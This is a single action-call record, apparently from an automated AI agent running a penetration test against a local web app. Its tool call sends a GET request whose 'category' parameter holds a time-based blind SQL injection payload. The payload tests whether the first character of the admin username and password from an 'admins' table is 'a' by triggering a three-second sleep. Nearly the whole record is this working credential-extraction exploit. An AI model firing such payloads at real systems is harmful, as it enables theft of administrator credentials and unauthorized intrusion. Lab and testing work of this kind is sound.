# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试首字符ASCII=97确认是否为a

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则首字符为a(97), 否则为b(98)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),1,1))=97,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"测试首字符ASCII=97确认是否为a","identifier":"sqli_time_blind_char1_97","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

